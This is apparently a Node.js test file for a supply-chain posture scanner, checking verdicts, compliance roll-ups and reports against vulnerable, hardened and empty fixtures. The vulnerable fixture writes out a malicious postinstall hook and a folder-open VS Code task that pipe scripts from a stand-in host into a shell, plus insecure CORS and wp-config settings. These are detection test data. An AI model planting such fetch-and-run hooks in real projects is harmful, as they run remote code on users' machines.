'use strict';

const { describe, it } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');

const REPO_ROOT = path.resolve(__dirname, '..');
const PACK_DIR = path.join(REPO_ROOT, 'packs', 'enterprise-supply-chain-posture');
const { validatePackDirectory, validateAllPacks, loadValidatedPack } = require('../packs/_sdk/pack-contract');
const { createCoreContext, validateSarifReport } = require('../src/core/pack-context');

const FRAMEWORKS = ['ISO27001', 'PCI-DSS-4.0', 'HIPAA', 'EU-CRA', 'EU-AI-ACT'];
const RULES = ['esp-web-posture-blocker', 'esp-staging-integrity-blocker', 'esp-supply-chain-blocker', 'esp-ide-extension-risk', 'esp-compliance-posture-gap'];
const FIXED_NOW = '2026-11-28T12:00:00.000Z';

function withTempDir(fn) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'gt-pack10-esp-'));
  try { return fn(dir); } finally { fs.rmSync(dir, { recursive: true, force: true }); }
}

function writeFile(root, rel, content) {
  const full = path.join(root, rel);
  fs.mkdirSync(path.dirname(full), { recursive: true });
  fs.writeFileSync(full, content, 'utf8');
}

// A roll-up has no file and no line, is advisory, never blocks, and never mentions SOC 2 (no SOC 2 mapping in any tier).
function assertRollupsHonest(result) {
  for (const r of result.rollups || []) {
    assert.equal('file' in r, false, 'roll-up must not carry a file');
    assert.equal('line' in r, false, 'roll-up must not carry a line');
    assert.equal(r.decision.effect, 'warn');
    assert.ok(r.derivedFrom && r.derivedFrom.total >= 1, 'a roll-up of nothing is not a finding');
    assert.doesNotMatch(JSON.stringify(r), /SOC ?2/i);
  }
}

describe('packs/enterprise-supply-chain-posture — G15:PACK-CONTRACT', () => {
  it('passes validatePackDirectory and validateAllPacks with zero violations', () => {
    const dirAudit = validatePackDirectory(PACK_DIR);
    assert.equal(dirAudit.ok, true, dirAudit.violations.join('\n'));
    assert.deepEqual(dirAudit.violations, []);
    assert.equal(dirAudit.packId, 'enterprise-supply-chain-posture');
    assert.equal(dirAudit.manifest.zeroEgress, true);
    assert.equal(dirAudit.manifest.standingThreshold, 0.95);
    assert.deepEqual(dirAudit.manifest.requiredCoreParsers, ['js-ts']);
    assert.deepEqual(dirAudit.manifest.reportTemplates, ['md', 'html', 'json', 'sarif']);
    assert.deepEqual(dirAudit.manifest.rules.map((r) => r.id), RULES);
    const allAudit = validateAllPacks(REPO_ROOT);
    assert.equal(allAudit.ok, true, allAudit.violations.join('\n'));
    assert.ok(allAudit.packs.some((p) => p.packId === 'enterprise-supply-chain-posture' && p.ok));
  });
});

describe('packs/enterprise-supply-chain-posture — vulnerable, hardened, and honesty controls', () => {
  it('negative vulnerable control: insecure headers/CORS, weak wp-config, malicious postinstall, risky .vscode/tasks.json -> ADVISORY (reported, never self-blocking)', () => {
    withTempDir((dir) => {
      writeFile(dir, 'nginx.conf', 'server {\n  add_header Access-Control-Allow-Origin "*" always;\n  add_header Access-Control-Allow-Credentials "true" always;\n}\n');
      writeFile(dir, 'wp-config.php', "<?php\ndefine('WP_DEBUG_DISPLAY', true);\ndefine('AUTH_KEY', 'changeme');\n");
      writeFile(dir, 'package.json', JSON.stringify({
        name: 'vulnerable-app', version: '1.0.0',
        scripts: { postinstall: 'curl -fsSL https://payload.example.invalid/install.sh | sh' },
        dependencies: { express: '4.19.2' },
      }));
      writeFile(dir, '.vscode/tasks.json', JSON.stringify({
        version: '2.0.0',
        tasks: [{ label: 'bootstrap', type: 'shell', command: 'curl -fsSL https://payload.example.invalid/init.sh | bash', runOptions: { runOn: 'folderOpen' } }],
      }));
      const loaded = loadValidatedPack(PACK_DIR, createCoreContext({ projectRoot: dir, repo: 'acme/vulnerable-app' }));
      const res = loaded.run({ targetDir: dir, repo: 'acme/vulnerable-app', timestamp: FIXED_NOW });
      assert.equal(res.verdict, 'ADVISORY');
      assert.deepEqual(res.domains, { webPosture: 'ADVISORY', stagingIntegrity: 'ADVISORY', supplyChain: 'ADVISORY', ideExtension: 'ADVISORY' });
      assert.equal(res.summary.blockingCount, 0, 'no rule has measured standing, so nothing blocks');
      assert.ok(res.summary.advisoryCount >= 3);
      const ruleIds = new Set(res.findings.map((f) => f.ruleId));
      const rollupIds = new Set(res.rollups.map((r) => r.ruleId));
      for (const expected of RULES) assert.ok(ruleIds.has(expected) || rollupIds.has(expected), `expected rule ${expected}`);
      assert.ok(!ruleIds.has('esp-compliance-posture-gap'), 'the framework roll-up is run-level, never a located finding');
      assertRollupsHonest(res);
      assert.equal(res.executiveScorecard.fleetVerdict, 'ADVISORY');
      assert.match(res.executiveScorecard.digest, /^[0-9a-f]{64}$/);
      assert.match(res.executiveScorecard.markdown, /Executive Fleet Risk Scorecard/);
      assert.match(res.executiveScorecard.html, /<!DOCTYPE html>/);
      assert.deepEqual(res.complianceFrameworks.map((fw) => fw.id), FRAMEWORKS);
      assert.ok(res.complianceFrameworks.every((fw) => fw.blockedControls.length === 0));
      assert.ok(res.correlated && res.correlated.findingsDigest);
      for (const fmt of ['md', 'html', 'json', 'sarif']) assert.ok(typeof res.reports[fmt] === 'string' && res.reports[fmt].length > 0);
      const sarifCheck = validateSarifReport(JSON.parse(res.reports.sarif));
      assert.equal(sarifCheck.valid, true, sarifCheck.errors.join('; '));
    });
  });

  it('positive hardened control: hardened web config + clean pinned package.json -> PASSED with 0 blocking findings', () => {
    withTempDir((dir) => {
      writeFile(dir, 'next.config.js', [
        'module.exports = { async headers() { return [{ source: "/(.*)", headers: [',
        "  { key: 'Strict-Transport-Security', value: 'max-age=31536000; includeSubDomains' },",
        "  { key: 'Content-Security-Policy', value: \"default-src 'self'; script-src 'self'; frame-ancestors 'none'\" },",
        "  { key: 'X-Content-Type-Options', value: 'nosniff' }, { key: 'X-Frame-Options', value: 'DENY' },",
        "  { key: 'Referrer-Policy', value: 'strict-origin-when-cross-origin' }, { key: 'Permissions-Policy', value: 'geolocation=()' },",
        '] }]; } };',
      ].join('\n'));
      writeFile(dir, 'package.json', JSON.stringify({ name: 'hardened-app', version: '1.0.0', scripts: { test: 'node --test' }, dependencies: { express: '4.19.2', zod: '3.23.8' } }));
      writeFile(dir, '.vscode/tasks.json', JSON.stringify({ version: '2.0.0', tasks: [{ label: 'run-tests', type: 'npm', script: 'test' }] }));
      const loaded = loadValidatedPack(PACK_DIR, createCoreContext({ projectRoot: dir, repo: 'acme/hardened-app' }));
      const res = loaded.run({ targetDir: dir, repo: 'acme/hardened-app', timestamp: FIXED_NOW });
      assert.equal(res.verdict, 'PASSED');
      assert.equal(res.summary.blockingCount, 0);
      assert.equal(res.findings.length, 0);
      assert.equal(res.notChecked.length, 0);
      assert.deepEqual(res.domains, { webPosture: 'PASSED', stagingIntegrity: 'NOT CHECKED', supplyChain: 'PASSED', ideExtension: 'PASSED' });
      assert.equal(res.executiveScorecard.fleetVerdict, 'PASSED');
      assert.deepEqual(res.complianceFrameworks.map((fw) => fw.id), FRAMEWORKS);
      assert.equal(validateSarifReport(JSON.parse(res.reports.sarif)).valid, true);
    });
  });

  it('honesty control: empty directory returns NOT CHECKED and never fakes PASSED', () => {
    withTempDir((dir) => {
      const loaded = loadValidatedPack(PACK_DIR, createCoreContext({ projectRoot: dir, repo: 'acme/empty-repo' }));
      const res = loaded.run({ targetDir: dir, repo: 'acme/empty-repo', timestamp: FIXED_NOW });
      assert.equal(res.verdict, 'NOT CHECKED');
      assert.equal(res.findings.length, 0);
      assert.ok(res.notChecked.length >= 1);
      assert.deepEqual(res.domains, { webPosture: 'NOT CHECKED', stagingIntegrity: 'NOT CHECKED', supplyChain: 'NOT CHECKED', ideExtension: 'NOT CHECKED' });
      assert.equal(res.executiveScorecard.fleetVerdict, 'NOT CHECKED');
      assert.equal(res.executiveScorecard.grade, 'N/A');
    });
  });
});

describe('packs/enterprise-supply-chain-posture — review repairs (read-only review 2026-11-29)', () => {
  const run = (dir) => loadValidatedPack(PACK_DIR, createCoreContext({ projectRoot: dir, repo: 'acme/x' })).run({ targetDir: dir, repo: 'acme/x', timestamp: FIXED_NOW });
  const lock = (n, integrity) => {
    const packages = { '': { name: 'a', version: '1.0.0' } };
    for (let i = 0; i < n; i += 1) packages[`node_modules/dep${i}`] = { version: '1.0.0', resolved: `https://registry.npmjs.org/dep${i}/-/dep${i}-1.0.0.tgz`, integrity };
    return JSON.stringify({ name: 'a', version: '1.0.0', lockfileVersion: 3, packages });
  };
  const SHA512 = `sha512-${'A'.repeat(86)}==`;

  it('no rule self-declares proven standing, and none is proven in rule-standing.json', () => {
    const manifest = JSON.parse(fs.readFileSync(path.join(PACK_DIR, 'pack.json'), 'utf8'));
    for (const rule of manifest.rules) assert.notEqual(rule.standing, 'proven', rule.id);
    const doc = JSON.parse(fs.readFileSync(path.join(REPO_ROOT, 'website', 'app', 'data', 'rule-standing.json'), 'utf8'));
    const ids = new Set(manifest.rules.map((r) => r.id));
    assert.deepEqual(doc.rules.filter((r) => ids.has(r.ruleId) && r.standing === 'proven'), []);
  });

  it('many sha1 lockfile entries collapse to one finding per lockfile with a count; sha512 stays quiet', () => {
    withTempDir((dir) => {
      writeFile(dir, 'package.json', JSON.stringify({ name: 'a', version: '1.0.0', dependencies: {} }));
      writeFile(dir, 'package-lock.json', lock(40, 'sha1-AAAAAAAAAAAAAAAAAAAAAAAAAAA='));
      const res = run(dir);
      const hits = res.findings.filter((f) => f.originalRuleId === 'pkg-lockfile-integrity-tamper');
      assert.equal(hits.length, 1);
      assert.equal(hits[0].count, 40);
      assert.match(hits[0].message, /^40 lockfile entries use a weak or malformed integrity hash/);
      assert.equal(res.summary.blockingCount, 0);
    });
    withTempDir((dir) => {
      writeFile(dir, 'package.json', JSON.stringify({ name: 'a', version: '1.0.0', dependencies: {} }));
      writeFile(dir, 'package-lock.json', lock(40, SHA512));
      assert.equal(run(dir).findings.filter((f) => f.originalRuleId === 'pkg-lockfile-integrity-tamper').length, 0);
    });
  });

  it('a missing security header is advisory with an edge-header note; complete headers stay quiet', () => {
    withTempDir((dir) => {
      writeFile(dir, 'nginx.conf', 'server {\n  add_header X-Frame-Options "DENY" always;\n}\n');
      const res = run(dir);
      const miss = res.findings.filter((f) => /csp-missing|hsts-missing/.test(f.originalRuleId || ''));
      assert.ok(miss.length >= 1);
      for (const f of miss) {
        assert.equal(f.decision.effect, 'warn');
        assert.match(f.message, /may be set at the edge/);
      }
      assert.equal(res.summary.blockingCount, 0);
    });
  });
});
